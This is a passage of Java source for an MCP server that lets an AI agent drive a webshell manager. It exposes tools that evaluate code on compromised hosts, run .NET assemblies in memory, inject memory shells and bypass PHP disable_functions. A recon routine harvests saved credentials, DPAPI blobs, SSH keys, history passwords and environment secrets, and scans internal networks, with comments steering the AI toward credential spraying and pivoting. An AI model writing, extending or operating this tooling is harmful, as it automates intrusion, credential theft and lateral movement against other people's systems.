            body.append("--- Codex TOML ---\n").append(buildCodexToml(host, transport)).append("\n");
            if (doWrite) {
                body.append(doWriteClaudeConfigs(true)).append("\n");
                body.append(doWriteCodexConfig(true)).append("\n");
            }
        } else {
            body.append("--- Claude JSON ---\n").append(buildMcpJson(host, transport)).append("\n");
            if (doWrite) body.append(doWriteClaudeConfigs(true)).append("\n");
        }

        if (a != null && a.get("outputPath") != null && !String.valueOf(a.get("outputPath")).trim().isEmpty()) {
            String outPath = String.valueOf(a.get("outputPath"));
            java.nio.file.Path safeOut = securityFilter.validateLocalFilePath(outPath, true);
            try {
                String content;
                if ("codex".equals(client) || "openai".equals(client)) content = buildCodexToml(host, transport);
                else if ("all".equals(client) || "both".equals(client)) content = buildMcpJson(host, transport) + "\n\n" + buildCodexToml(host, transport);
                else content = buildMcpJson(host, transport);
                if (safeOut.getParent() != null && !Files.exists(safeOut.getParent())) {
                    Files.createDirectories(safeOut.getParent());
                }
                Files.write(safeOut, content.getBytes(StandardCharsets.UTF_8));
                return "\u5df2\u5199\u5165: " + safeOut + "\n" + extra + body;
            } catch (Exception e) {
                throw McpToolException.ioError("\u5199\u5165\u5931\u8d25: " + e.getMessage(), e);
            }
        }
        if (!doWrite) {
            extra.append("\u63d0\u793a: write=true \u53ef\u5199\u5165\u672c\u673a\u9ed8\u8ba4 Claude/Codex \u914d\u7f6e\u8def\u5f84; client=claude|codex|all; transport=http|sse\n\n");
        }
        return extra + body.toString();
    }

    // ==================== Serialization ====================
    private String serializeShell(ShellEntity sh) {
        return enc(sh.getUrl())+""+enc(sh.getPassword())+""+enc(sh.getSecretKey())+""
            +enc(sh.getPayload())+""+enc(sh.getCryption())+""+enc(sh.getEncoding())+""
            +enc(sh.getHeaderS())+""+enc(sh.getReqLeft())+""+enc(sh.getReqRight())+""
            +sh.getConnTimeout()+""+sh.getReadTimeout()+""
            +enc(sh.getProxyType())+""+enc(sh.getProxyHost())+""+sh.getProxyPort()+""
            +enc(sh.getRemark())+""+enc(sh.getC2ProfileName()!=null?sh.getC2ProfileName():"")+""
            +sh.getMaxErrRetry()+""+sh.getOnceBigFileDownloadByteNum()+""+sh.getOnceBigFileUploadByteNum()+""
            +sh.getBigFileDownloadThreadNum()+""+sh.isMergeResponseCookie()+""
            +enc(sh.getClientCertPath())+""+enc(sh.getClientCertPassword())+""+enc(sh.getGroup());
    }
    private static String enc(String v) {
        if (v == null) return "";
        try { return java.net.URLEncoder.encode(v, "UTF-8"); } catch (Exception e) { return v; }
    }
    private static String dec(String v) {
        if (v == null || v.isEmpty()) return "";
        try { return java.net.URLDecoder.decode(v, "UTF-8"); } catch (Exception e) { return v; }
    }

    // ==================== JSON Builder ====================
    private static String j(Object... kv) {
        StringBuilder sb = new StringBuilder("{");
        for (int i = 0; i < kv.length; i += 2) { if (i>0)sb.append(","); sb.append("\"").append(kv[i]).append("\":").append(toJson(kv[i+1])); }
        return sb.append("}").toString();
    }
    private static Raw m(Object... kv) {
        StringBuilder sb = new StringBuilder("{");
        for (int i = 0; i < kv.length; i += 2) { if (i>0)sb.append(","); sb.append("\"").append(kv[i]).append("\":").append(toJson(kv[i+1])); }
        return new Raw(sb.append("}").toString());
    }
    private static Raw a(Object... items) {
        StringBuilder sb = new StringBuilder("[");
        for (int i = 0; i < items.length; i++) { if (i>0)sb.append(","); sb.append(toJson(items[i])); }
        return new Raw(sb.append("]").toString());
    }
    private static String t(String name, String desc, String inputSchema) {
        return "{\"name\":\""+esc(name)+"\",\"description\":\""+esc(desc)+"\",\"inputSchema\":"+inputSchema+"}";
    }
    private static String p(Object... kv) {
        StringBuilder props = new StringBuilder("{");
        StringBuilder required = new StringBuilder();
        for (int i = 0; i < kv.length; i += 2) {
            String k = (String) kv[i];
            Object v = kv[i+1];
            if (v instanceof String && ((String)v).startsWith("\u5fc5")) {
                if (required.length()>0) required.append(",");
                required.append("\"").append(k).append("\"");
                props.append("\"").append(k).append("\":{\"type\":\"string\",\"description\":\"").append(esc((String)v)).append("\"}");
            } else if (v instanceof String) {
                props.append("\"").append(k).append("\":{\"type\":\"string\",\"description\":\"").append(esc((String)v)).append("\"}");
            } else {
                props.append("\"").append(k).append("\":").append(toJson(v));
            }
            if (i+2 < kv.length) props.append(",");
        }
        props.append("}");
        String reqStr = required.length()>0 ? ",\"required\":["+required+"]" : "";
        return "{\"type\":\"object\",\"properties\":"+props+reqStr+"}";
    }
    private static String s(String desc) { return desc; }
    private static String i() { return "{\"type\":\"integer\",\"description\":\"\"}"; }

    /** Pre-built JSON fragment: emitted verbatim by toJson(), never quoted. */
    private static final class Raw {
        final String json;
        Raw(String json) { this.json = json; }
        public String toString() { return json; }
    }

    private static String toJson(Object v) {
        if (v == null) return "null";
        if (v instanceof Raw) return ((Raw) v).json;
        if (v instanceof Boolean) return v.toString();
        if (v instanceof Number) return v.toString();
        // Every String is a JSON string literal. It used to be passed through
        // unquoted whenever it started with '{' or '[' so that pre-built JSON
        // could be nested; that also caught plain tool output such as
        // oplog_query's "[2026-06-24 09:22:01] nox | ..." lines and emitted
        // invalid JSON, which broke the client with "MCP error -3" and dropped
        // the SSE stream. Nested JSON now goes through Raw instead.
        if (v instanceof String) return "\"" + esc((String) v) + "\"";
        return "\"" + esc(v.toString()) + "\"";
    }
    private static String esc(String s) {
        if (s == null) return "";
        StringBuilder sb = new StringBuilder(s.length()+8);
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            switch (c) {
                case '"': sb.append("\\\""); break;
                case '\\': sb.append("\\\\"); break;
                case '\n': sb.append("\\n"); break;
                case '\r': sb.append("\\r"); break;
                case '\t': sb.append("\\t"); break;
                default:
                    // Other C0 control characters are not legal raw inside a JSON
                    // string either (target output can contain them).
                    if (c < 0x20) sb.append(String.format("\\u%04x", (int) c));
                    else sb.append(c);
            }
        }
        return sb.toString();
    }
    // ==================== GENERIC PLUGIN DRIVER (plugin_invoke, 2026-11-26) ====================
    // Reflectively instantiates any scanned plugin, fills its input components,
    // clicks a button handler and collects text/table output. This covers every
    // plugin that has no hand-written @McpTool without touching jar-only classes.

    private static String str(Object o) {
        if (o == null) return null;
        String s = String.valueOf(o);
        return s.isEmpty() || "null".equals(s) ? null : s;
    }

    private Class<?> findPluginClass(String pluginName, String payloadName) {
        java.util.List<Class> classes = scanPluginClasses();
        Class<?> fallback = null;
        for (Class<?> c : classes) {
            PluginAnnotation pa = c.getAnnotation(PluginAnnotation.class);
            if (pa == null) continue;
            boolean nameHit = pa.Name().equalsIgnoreCase(pluginName)
                    || c.getSimpleName().equalsIgnoreCase(pluginName);
            if (!nameHit) continue;
            if (payloadName != null && payloadName.equals(pa.payloadName())) return c;
            if (fallback == null) fallback = c;
        }
        return fallback;
    }

    private static java.lang.reflect.Field findFieldOf(Class<?> c, String name) {
        while (c != null && c != Object.class) {
            try { return c.getDeclaredField(name); } catch (NoSuchFieldException e) { c = c.getSuperclass(); }
        }
        return null;
    }

    private Object findFieldValue(Object owner, String name) {
        java.lang.reflect.Field f = findFieldOf(owner.getClass(), name);
        if (f == null) return null;
        try {
            f.setAccessible(true);
            return f.get(owner);
        } catch (Throwable t) {
            return null;
        }
    }

    private boolean setFieldValue(Object owner, String name, Object value) throws Exception {
        java.lang.reflect.Field f = findFieldOf(owner.getClass(), name);
        if (f == null) return false;
        f.setAccessible(true);
        Object target = f.get(owner);
        String v = String.valueOf(value);
        if (target instanceof javax.swing.JTextField) { ((javax.swing.JTextField) target).setText(v); return true; }
        if (target instanceof javax.swing.text.JTextComponent) { ((javax.swing.text.JTextComponent) target).setText(v); return true; }
        if (target instanceof javax.swing.JComboBox) {
            javax.swing.JComboBox<?> cb = (javax.swing.JComboBox<?>) target;
            for (int i = 0; i < cb.getItemCount(); i++) {
                Object it = cb.getItemAt(i);
                if (it != null && v.equalsIgnoreCase(String.valueOf(it))) { cb.setSelectedIndex(i); return true; }
            }
            return false;
        }
        if (target instanceof javax.swing.JToggleButton) { ((javax.swing.JToggleButton) target).setSelected(Boolean.parseBoolean(v)); return true; }
        Class<?> ft = f.getType();
        if (ft == String.class) { f.set(owner, v); return true; }
        if (ft == boolean.class || ft == Boolean.class) { f.set(owner, Boolean.valueOf(Boolean.parseBoolean(v))); return true; }
        if (ft == int.class || ft == Integer.class) {
            try { f.set(owner, Integer.valueOf(v.trim())); return true; } catch (NumberFormatException e) { return false; }
        }
        return false;
    }

    private String dumpTable(javax.swing.JTable t, String name) {
        StringBuilder sb = new StringBuilder("[").append(name).append("]\n");
        javax.swing.table.TableModel m = t.getModel();
        int rows = m.getRowCount(), cols = m.getColumnCount();
        if (rows == 0) return "";
        for (int j = 0; j < cols; j++) { if (j > 0) sb.append('\t'); sb.append(m.getColumnName(j)); }
        sb.append('\n');
        for (int i = 0; i < rows; i++) {
            for (int j = 0; j < cols; j++) { if (j > 0) sb.append('\t'); Object cv = m.getValueAt(i, j); sb.append(cv == null ? "" : String.valueOf(cv)); }
            sb.append('\n');
        }
        return sb.toString();
    }

    /** asyncClick 的按钮处理器线程是否还活着（GuardedClickListener 固定命名 gsl5-click）。 */
    private boolean hasLiveClickThread() {
        for (Thread t : Thread.getAllStackTraces().keySet()) {
            if (t.isAlive() && "gsl5-click".equals(t.getName())) {
                return true;
            }
        }
        return false;
    }

    private String collectPluginOutput(Object plugin) {
        StringBuilder areas = new StringBuilder();
        StringBuilder tables = new StringBuilder();
        Class<?> c = plugin.getClass();
        while (c != null && c != Object.class) {
            for (java.lang.reflect.Field f : c.getDeclaredFields()) {
                f.setAccessible(true);
                Object v;
                try { v = f.get(plugin); } catch (Throwable t) { continue; }
                if (v instanceof javax.swing.text.JTextComponent) {
                    String txt = ((javax.swing.text.JTextComponent) v).getText();
                    if (txt != null && txt.trim().length() > 0) {
                        if (f.getName().toLowerCase().contains("result")) areas.insert(0, txt + "\n");
                        else areas.append("[").append(f.getName()).append("]\n").append(txt).append("\n");
                    }
                } else if (v instanceof javax.swing.JTable) {
                    tables.append(dumpTable((javax.swing.JTable) v, f.getName()));
                }
            }
            c = c.getSuperclass();
        }
        if (areas.length() > 0) return areas.toString().trim();
        return tables.toString().trim();
    }

    private java.lang.reflect.Method findClickMethod(Class<?> clazz, String name) {
        Class<?> c = clazz;
        while (c != null && c != Object.class) {
            for (java.lang.reflect.Method m : c.getDeclaredMethods()) {
                if (m.getName().equals(name) && m.getParameterTypes().length == 1) return m;
            }
            c = c.getSuperclass();
        }
        return null;
    }

    /** Core driver: init plugin on shell, fill fields, click handler, wait for stable output. */
    private String drivePlugin(ShellEntity sh, String pluginName, Map<String, Object> fields,
                               String action, long waitMs) throws Exception {
        Class<?> clazz = findPluginClass(pluginName, sh.getPayload());
        if (clazz == null) throw new RuntimeException("未找到插件: " + pluginName + " (payload=" + sh.getPayload() + ")");
        Object plugin = clazz.newInstance();
        java.lang.reflect.Method init = null;
        for (java.lang.reflect.Method m : clazz.getMethods()) {
            if ("init".equals(m.getName()) && m.getParameterTypes().length == 1
                    && m.getParameterTypes()[0] == ShellEntity.class) { init = m; break; }
        }
        if (init == null) throw new RuntimeException("插件无 init(ShellEntity): " + clazz.getName());
        init.invoke(plugin, sh);
        for (Map.Entry<String, Object> e : fields.entrySet()) {
            if (!setFieldValue(plugin, e.getKey(), e.getValue())) {
                throw new RuntimeException("字段设置失败(名字/类型不符): " + e.getKey());
            }
        }
        java.lang.reflect.Method handler;
        if (action != null && !action.isEmpty()) {
            handler = findClickMethod(clazz, action);
            if (handler == null) throw new RuntimeException("未找到方法: " + action);
        } else {
            handler = null;
            Class<?> c = clazz;
            outer:
            while (c != null && c != Object.class) {
                for (java.lang.reflect.Method m : c.getDeclaredMethods()) {
                    if (m.getName().endsWith("ButtonClick") && m.getParameterTypes().length == 1) { handler = m; break outer; }
                }
                c = c.getSuperclass();
            }
            if (handler == null) throw new RuntimeException("插件无 *ButtonClick 方法, 请显式传 action");
        }
        handler.setAccessible(true);
        // 优先「真的点按钮」：子类常在 init 里把父类按钮的监听器替换成自己的分发逻辑
        // （如 csharp ShellcodeLoader 的 Run 被换成 onRun，Inline 模式只在监听器里）。
        // 直接反射调用父类 xxxButtonClick 会绕过这段逻辑，表现为点了没反应。
        boolean clicked = false;
        if (handler.getName().endsWith("ButtonClick")) {
            String buttonField = handler.getName().substring(0, handler.getName().length() - "Click".length());
            Object btn = findFieldValue(plugin, buttonField);
            if (btn instanceof javax.swing.AbstractButton
                    && ((javax.swing.AbstractButton) btn).getActionListeners().length > 0) {
                final javax.swing.AbstractButton button = (javax.swing.AbstractButton) btn;
                javax.swing.SwingUtilities.invokeAndWait(new Runnable() {
                    public void run() { button.doClick(); }
                });
                clicked = true;
            }
        }
        if (!clicked) {
            try {
                handler.invoke(plugin, new Object[]{ null });
            } catch (java.lang.reflect.InvocationTargetException ite) {
                Throwable c = ite.getCause() != null ? ite.getCause() : ite;
                throw new RuntimeException("插件执行异常: " + c.getClass().getName() + ": " + c.getMessage());
            }
        } else {
            // ApplicationContext.asyncClick=true 时 GuardedClickListener 把 handler 丢到
            // "gsl5-click" 线程，doClick 立刻返回。不等它结束就快照，会读到点击前的旧文本
            // （静态字段非空时 1.2 秒就判"稳定"），插件输出整个丢失。
            long clickDeadline = System.currentTimeMillis() + waitMs;
            while (System.currentTimeMillis() < clickDeadline && hasLiveClickThread()) {
                McpTaskManager.checkCancelledNow();
                Thread.sleep(200L);
            }
        }
        String last = collectPluginOutput(plugin);
        int stable = 0;
        long clickAt = System.currentTimeMillis();
        long deadline = clickAt + waitMs;
        while (System.currentTimeMillis() < deadline && stable < 3) {
            McpTaskManager.checkCancelledNow();
            Thread.sleep(400);
            String now = collectPluginOutput(plugin);
            // 异步插件（potato_tool 的进程内 mimikatz 等）点完按钮只是下发任务：
            //  1) 下发前要上传 memfile / 做预检，result 区是空的，这时候文本"没变"
            //     不代表完成，给 10 秒宽限期；
            //  2) 任务跑起来后输出里有 state=running，必须一直等到状态变化。
            boolean asyncRunning = now.contains("state=running") || now.contains("state=pending");
            boolean emptyInGrace = now.trim().isEmpty()
                    && System.currentTimeMillis() - clickAt < 10000L;
            if (now.equals(last)) {
                if (asyncRunning || emptyInGrace) stable = 0;
                else stable++;
            } else {
                stable = 0;
                if (now.length() > last.length()) {
                    McpTaskManager.emitOutput(now.substring(last.length()));
                }
                last = now;
            }
        }
        return last.length() == 0 ? "(插件未产生文本输出; 结果可能在表格/弹窗, 或执行失败被插件内吞)" : last;
    }

    @SuppressWarnings("unchecked")
    private String pluginInvoke(Map<String, Object> a) throws Exception {
        ShellEntity sh = getShellInit(a);
        String pluginName = str(a.get("plugin"));
        if (pluginName == null) throw new RuntimeException("缺少参数: plugin");
        Map<String, Object> fields = a.get("fields") instanceof Map
                ? (Map<String, Object>) a.get("fields") : new java.util.HashMap<String, Object>();
        String action = str(a.get("action"));
        long waitMs = str(a.get("waitMs")) == null ? 30000L : Long.parseLong(str(a.get("waitMs")));
        return drivePlugin(sh, pluginName, fields, action, waitMs);
    }

    // ---- curated presets: clean schemas over the same driver ----

    private String pluginEvalCode(Map<String, Object> a) throws Exception {
        ShellEntity sh = getShellInit(a);
        String code = str(a.get("code"));
        if (code == null) throw new RuntimeException("缺少参数: code");
        Map<String, Object> fields = new java.util.HashMap<String, Object>();
        String pluginName, action;
        if ("PhpDynamicPayload".equals(sh.getPayload())) {
            pluginName = "P_Eval_Code"; fields.put("phpCodeTextArea", code); action = "runCodeButtonClick";
        } else if ("JavaDynamicPayload".equals(sh.getPayload())) {
            pluginName = "EvalCode"; fields.put("javaCodeTextArea", code); action = "runJavaCodeButtonClick";
        } else {
            throw new RuntimeException("EvalCode 暂不支持 payload: " + sh.getPayload());
        }
        return drivePlugin(sh, pluginName, fields, action, 60000L);
    }

    private String pluginExecAssembly(Map<String, Object> a) throws Exception {
        ShellEntity sh = getShellInit(a);
        String localPath = str(a.get("localPath"));
        if (localPath == null) throw McpToolException.invalidParam("缺少参数: localPath");
        java.nio.file.Path safeLocal = securityFilter.validateLocalFilePath(localPath, false);
        if (!safeLocal.toFile().isFile()) throw McpToolException.notFound("本地文件不存在: " + safeLocal);
        Map<String, Object> fields = new java.util.HashMap<String, Object>();
        fields.put("executableAssemblyFileTextField", safeLocal.toString());
        String args = str(a.get("args"));
        if (args != null) fields.put("commandLineTextField", args);
        return drivePlugin(sh, "InlineExecuteAssembly", fields, "runButtonClick", 120000L);
    }

    private String pluginPortScan(Map<String, Object> a) throws Exception {
        ShellEntity sh = getShellInit(a);
        String host = str(a.get("host"));
        String ports = str(a.get("ports"));
        if (host == null || ports == null) throw new RuntimeException("缺少参数: host/ports");
        Map<String, Object> fields = new java.util.HashMap<String, Object>();
        fields.put("hostTextField", host);
        fields.put("portTextField", ports);
        String onlyOpen = str(a.get("onlyOpen"));
        fields.put("onlyOpenPortCheckBox", onlyOpen == null ? "true" : onlyOpen);
        long waitMs = str(a.get("waitMs")) == null ? 180000L : Long.parseLong(str(a.get("waitMs")));
        return drivePlugin(sh, "PortScan", fields, "scanButtonClick", waitMs);
    }

    private String pluginEnumDbConn(Map<String, Object> a) throws Exception {
        ShellEntity sh = getShellInit(a);
        return drivePlugin(sh, "EnumDatabaseConn", new java.util.HashMap<String, Object>(),
                "enumDatabaseConnButtonClick", 60000L);
    }

    private String pluginMemShellInject(Map<String, Object> a) throws Exception {
        ShellEntity sh = getShellInit(a);
        String pass = str(a.get("pass"));
        String key = str(a.get("key"));
        if (pass == null || key == null) throw new RuntimeException("缺少参数: pass/key");
        Map<String, Object> fields = new java.util.HashMap<String, Object>();
        fields.put("passwordTextField", pass);
        fields.put("keyTextField", key);
        String r = drivePlugin(sh, "MemoryShellInject", fields, "injectButtonClick", 60000L);
        return "[警告] 内存马注入会污染容器, 同容器后续测试可能受影响\n" + r;
    }

    private String pluginBypassDf(Map<String, Object> a) throws Exception {
        ShellEntity sh = getShellInit(a);
        String mode = str(a.get("mode"));
        String command = str(a.get("command"));
        if (mode == null || command == null) throw new RuntimeException("缺少参数: mode/command");
        String cmdField, tmpField, action;
        if ("mem".equals(mode)) { cmdField = "memCommandTextField"; tmpField = "memTempPathTextField"; action = "memRunButtonClick"; }
        else if ("env".equals(mode)) { cmdField = "envCommandTextField"; tmpField = "envTempPathTextField"; action = "envRunButtonClick"; }
        else if ("fpm".equals(mode)) { cmdField = "fpmCommandTextField"; tmpField = "fpmTempPathTextField"; action = "fpmRunButtonClick"; }
        else if ("amc".equals(mode)) { cmdField = "amcCommandTextField"; tmpField = null; action = "amcRunButtonClick"; }
        else throw new RuntimeException("mode 必须是 mem|env|fpm|amc");
        Map<String, Object> fields = new java.util.HashMap<String, Object>();
        fields.put(cmdField, command);
        String tempPath = str(a.get("tempPath"));
        if (tmpField != null && tempPath != null) fields.put(tmpField, tempPath);
        return drivePlugin(sh, "BypassDisableFunctions", fields, action, 90000L);
    }

    // ==================== INTRANET PIVOT TOOLKIT via shell command execution (2026-11-26) ====================
    // Design: MCP is the brain, the shell is the leg. Every tool below only uses
    // pl.execCommand() on the current shell, parses the raw output into structured
    // JSON, and returns it so the AI can pick the next hop without reading walls of text.

    private static boolean isWindowsShell(Payload pl) {
        String os = pl.getOsInfo();
        return os != null && os.toLowerCase().contains("win");
    }

    private static String execRaw(Payload pl, String cmd, boolean isWin) {
        if (isWin && cmd.contains("\n")) cmd = "cmd /c " + cmd.replace("\r", "").replace("\n", " & ");
        String r = pl.execCommand(cmd);
        return r == null ? "" : r;
    }

    /** Run a command, return trimmed output or "(timeout/empty)" marker; never throws. */
    private static String safeExec(Payload pl, String cmd, boolean isWin) {
        try {
            String r = execRaw(pl, cmd, isWin).trim();
            return r.isEmpty() ? "(no output)" : r;
        } catch (Throwable t) {
            return "(error: " + t.getClass().getSimpleName() + ": " + t.getMessage() + ")";
        }
    }

    private static java.util.Set<String> ipv4Set(String text) {
        java.util.Set<String> out = new java.util.LinkedHashSet<String>();
        java.util.regex.Matcher m = java.util.regex.Pattern
                .compile("\\b((?:\\d{1,3}\\.){3}\\d{1,3})\\b").matcher(text);
        while (m.find()) out.add(m.group(1));
        return out;
    }

    /** net_recon: one-shot structured intel dump from the shell's vantage point. */
    private String netRecon(Map<String, Object> a) {
        if (str(a.get("shellId")) == null) throw new RuntimeException("缺少参数: shellId");
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        boolean win = isWindowsShell(pl);
        java.util.LinkedHashMap<String, Object> r = new java.util.LinkedHashMap<String, Object>();
        r.put("vantage", sh.getUrl() == null ? "" : sh.getUrl());
        r.put("os", pl.getOsInfo());
        r.put("whoami", safeExec(pl, win ? "whoami" : "id", win));
        r.put("hostname", safeExec(pl, "hostname", win));
        if (win) {
            r.put("ipconfig", safeExec(pl, "ipconfig /all", win));
            r.put("route", safeExec(pl, "route print -4", win));
            r.put("arp", safeExec(pl, "arp -a", win));
            r.put("netstat_listening", safeExec(pl, "netstat -ano | findstr LISTENING", win));
            r.put("domain", safeExec(pl, "wmic ntdomain get DnsForestName,DomainControllerName,DomainName 2>nul", win));
            r.put("domain_controllers", safeExec(pl, "nltest /dclist: 2>nul", win));
            r.put("domain_admins", safeExec(pl, "net group \"Domain Admins\" /domain 2>nul", win));
            r.put("local_admins", safeExec(pl, "net localgroup administrators", win));
            r.put("local_users", safeExec(pl, "net user", win));
            r.put("domain_computers_sample", safeExec(pl, "net group \"Domain Computers\" /domain 2>nul", win));
            r.put("shares", safeExec(pl, "net share", win));
            r.put("saved_cred", safeExec(pl, "cmdkey /list", win));
            r.put("saved_dpapi_blobs", safeExec(pl, "dir /b /a %APPDATA%\\Microsoft\\Credentials 2>nul", win));
            r.put("proxy", safeExec(pl, "netsh winhttp show proxy", win));
            r.put("rdp_status", safeExec(pl, "reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections", win));
            r.put("winrm_status", safeExec(pl, "winrm enumerate winrm/config/listener 2>nul", win));
            r.put("firewall_profiles", safeExec(pl, "netsh advfirewall show allprofiles state", win));
            r.put("recent_rdp", safeExec(pl, "reg query \"HKCU\\Software\\Microsoft\\Terminal Server Client\\Servers\" 2>nul", win));
            r.put("mounted_shares", safeExec(pl, "net use", win));
            r.put("scheduled_tasks", safeExec(pl, "schtasks /query /fo LIST 2>nul | findstr /i \"TaskName\"", win));
            r.put("antivirus", safeExec(pl, "wmic /namespace:\\\\root\\SecurityCenter2 path AntiVirusProduct get displayName 2>nul", win));
            r.put("lateral_tools", safeExec(pl, "where powershell psexec wmic net session winrm 2>nul", win));
            r.put("password_hints", safeExec(pl,
                    "reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\UnattendedInstall\" 2>nul & reg query HKCU\\Software\\SimonTatham\\PuTTY\\Sessions 2>nul", win));
        } else {
            r.put("ip_addr", safeExec(pl, "ip addr 2>/dev/null || ifconfig -a", win));
            r.put("route", safeExec(pl, "ip route 2>/dev/null || route -n", win));
            r.put("arp", safeExec(pl, "ip neigh 2>/dev/null || arp -a", win));
            r.put("netstat_listening", safeExec(pl, "netstat -tlnp 2>/dev/null || ss -tlnp", win));
            r.put("resolv", safeExec(pl, "cat /etc/resolv.conf /etc/hosts 2>/dev/null", win));
            r.put("ssh_dir", safeExec(pl, "ls -la ~/.ssh /root/.ssh 2>/dev/null; cat ~/.ssh/config 2>/dev/null", win));
            r.put("known_hosts_sample", safeExec(pl, "cut -d' ' -f1 ~/.ssh/known_hosts 2>/dev/null | head -50", win));
            r.put("history_hints", safeExec(pl, "grep -hiE 'ssh |sshpass|mysql |-p|passw|redis|token' ~/.bash_history ~/.mysql_history 2>/dev/null | tail -40", win));
            r.put("env_secrets", safeExec(pl, "env | grep -iE 'pass|secret|token|key' 2>/dev/null", win));
            r.put("proc_hints", safeExec(pl, "ps aux 2>/dev/null | grep -iE 'java|mysql|redis|nginx|tomcat|docker|kube' | grep -v grep | head -20", win));
            r.put("docker_socket", safeExec(pl, "ls -la /var/run/docker.sock 2>/dev/null; docker ps 2>/dev/null", win));
            r.put("cron", safeExec(pl, "ls -la /etc/cron* 2>/dev/null; crontab -l 2>/dev/null", win));
            r.put("sudo", safeExec(pl, "sudo -n -l 2>&1 | head -20", win));
            r.put("kernel", safeExec(pl, "uname -a; cat /etc/os-release 2>/dev/null | head -3", win));
        }
        // Derive candidate segments / live neighbours from the raw dumps
        java.util.Set<String> segments = new java.util.LinkedHashSet<String>();
        java.util.Set<String> neighbours = new java.util.LinkedHashSet<String>();
        for (String k : new String[]{"ipconfig", "ip_addr"}) {
            Object v = r.get(k);
            if (v instanceof String) segments.addAll(ipv4Set((String) v));
        }
        for (String k : new String[]{"arp", "recent_rdp", "mounted_shares", "known_hosts_sample"}) {
            Object v = r.get(k);
            if (v instanceof String) neighbours.addAll(ipv4Set((String) v));
        }
        r.put("candidate_ips", new java.util.ArrayList<String>(neighbours));
        r.put("seen_ips", new java.util.ArrayList<String>(segments));
        r.put("_next", "net_scan hosts=<candidate_ips 或网段> → cred_spray → pivot_exec");
        return McpJsonUtil.toJson(r);
    }

    /** net_scan: port/alive scan executed FROM the shell host, structured result. */
    private String netScan(Map<String, Object> a) {
        if (str(a.get("shellId")) == null) throw new RuntimeException("缺少参数: shellId");
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        boolean win = isWindowsShell(pl);
        String hosts = str(a.get("hosts"));
        String ports = str(a.get("ports"));
        String mode = str(a.get("mode"));
        if (hosts == null) throw new RuntimeException("缺少参数: hosts (ip 列表或 CIDR, 如 10.0.0.0/24 或 10.0.0.1,10.0.0.2)");
        if (ports == null) ports = "22,80,135,139,443,445,1433,3306,3389,5432,6379,8080,9200";
        if (mode == null) mode = "tcp";
        boolean aliveOnly = "alive".equals(mode) || "ping".equals(mode);
        String cmd;
        String raw;
        if (win) {
            // PowerShell runspace parallel Test-NetConnection; CIDR expanded inline
            String ps = aliveOnly
                ? "$ProgressPreference='SilentlyContinue'; $r=@(); foreach($h in @(" + csv(hosts) + ")){ if(Test-Connection -ComputerName $h -Count 1 -Quiet -ErrorAction SilentlyContinue){$r+=$h} }; $r -join \"`n\""
                : "$ProgressPreference='SilentlyContinue'; $out=@(); $hs=@(" + csv(hosts) + "); $ps=@(" + ports + "); foreach($h in $hs){ foreach($p in $ps){ $c=New-Object Net.Sockets.TcpClient; $ar=$c.BeginConnect($h,$p,$null,$null); if($ar.AsyncWaitHandle.WaitOne(600) -and $c.Connected){$out+=(\"{0}:{1}\" -f $h,$p)}; $c.Close() } }; $out -join \"`n\"";
            cmd = "powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command \"" + ps.replace("\"", "\\\"") + "\"";
            raw = safeExec(pl, cmd, win);
        } else {
            if (aliveOnly) {
                cmd = "for h in " + hosts.replace(",", " ") + "; do ping -c1 -W1 $h >/dev/null 2>&1 && echo $h; done";
            } else {
                cmd = "for h in " + hosts.replace(",", " ") + "; do for p in " + ports.replace(",", " ") + "; do (echo >/dev/tcp/$h/$p) >/dev/null 2>&1 && echo $h:$p; done; done";
            }
            raw = safeExec(pl, cmd, win);
        }
        java.util.List<String> open = new java.util.ArrayList<String>();
        java.util.LinkedHashMap<String, java.util.List<String>> byHost = new java.util.LinkedHashMap<String, java.util.List<String>>();
        java.util.Set<String> live = new java.util.LinkedHashSet<String>();
        for (String line : raw.split("\n")) {
            line = line.trim();
            if (line.isEmpty() || line.startsWith("(")) continue;
            int c = line.lastIndexOf(':');
            if (c > 0 && line.indexOf(':', c + 1) < 0) {
                String h = line.substring(0, c), p = line.substring(c + 1);
                if (p.matches("\\d+")) {
                    open.add(line);
                    java.util.List<String> l = byHost.get(h);
                    if (l == null) { l = new java.util.ArrayList<String>(); byHost.put(h, l); }
                    l.add(p);
                    live.add(h);
                    continue;
                }
            }
            if (line.matches("(?:\\d{1,3}\\.){3}\\d{1,3}")) live.add(line);
        }
        java.util.LinkedHashMap<String, Object> r = new java.util.LinkedHashMap<String, Object>();
        r.put("hosts", hosts);
        r.put("mode", aliveOnly ? "alive" : "tcp");
        r.put("alive_count", live.size());
        r.put("alive", new java.util.ArrayList<String>(live));
        if (!aliveOnly) {
            r.put("open_count", open.size());
            r.put("open", byHost);
            java.util.List<String> svc = new java.util.ArrayList<String>();
            for (java.util.Map.Entry<String, java.util.List<String>> e : byHost.entrySet()) {
                for (String p : e.getValue()) svc.add(e.getKey() + ":" + p + " " + portService(p));
            }
            r.put("services", svc);
        }
        if (raw.startsWith("(")) r.put("raw", raw);
        r.put("_next", "按 services 里的协议选 pivot_exec：smb(445)/winrm(5985,5986)/ssh(22)/mssql(1433)/rdp(3389)/redis(6379)");
        return McpJsonUtil.toJson(r);
    }

    private static String csv(String s) {
        StringBuilder sb = new StringBuilder();
        for (String p : s.split("[,\\s]+")) {
            if (p.contains("/")) {
                for (String ip : expandCidr(p)) { if (sb.length() > 0) sb.append(','); sb.append('\'').append(ip).append('\''); }
            } else if (p.length() > 0) {
                if (sb.length() > 0) sb.append(',');
                sb.append('\'').append(p).append('\'');
            }
        }
        return sb.toString();
    }

    private static java.util.List<String> expandCidr(String cidr) {
        java.util.List<String> out = new java.util.ArrayList<String>();
        try {
            String[] parts = cidr.split("/");
            String[] o = parts[0].split("\\.");
            int base = (Integer.parseInt(o[0]) << 24) | (Integer.parseInt(o[1]) << 16) | (Integer.parseInt(o[2]) << 8) | Integer.parseInt(o[3]);
            int bits = parts.length > 1 ? Integer.parseInt(parts[1]) : 32;
            int size = bits == 32 ? 1 : Math.min(1 << (32 - bits), 1024);
            for (int i = 0; i < size; i++) {
                int ip = base + i;
                out.add(((ip >> 24) & 255) + "." + ((ip >> 16) & 255) + "." + ((ip >> 8) & 255) + "." + (ip & 255));
            }
        } catch (Exception ignore) { }
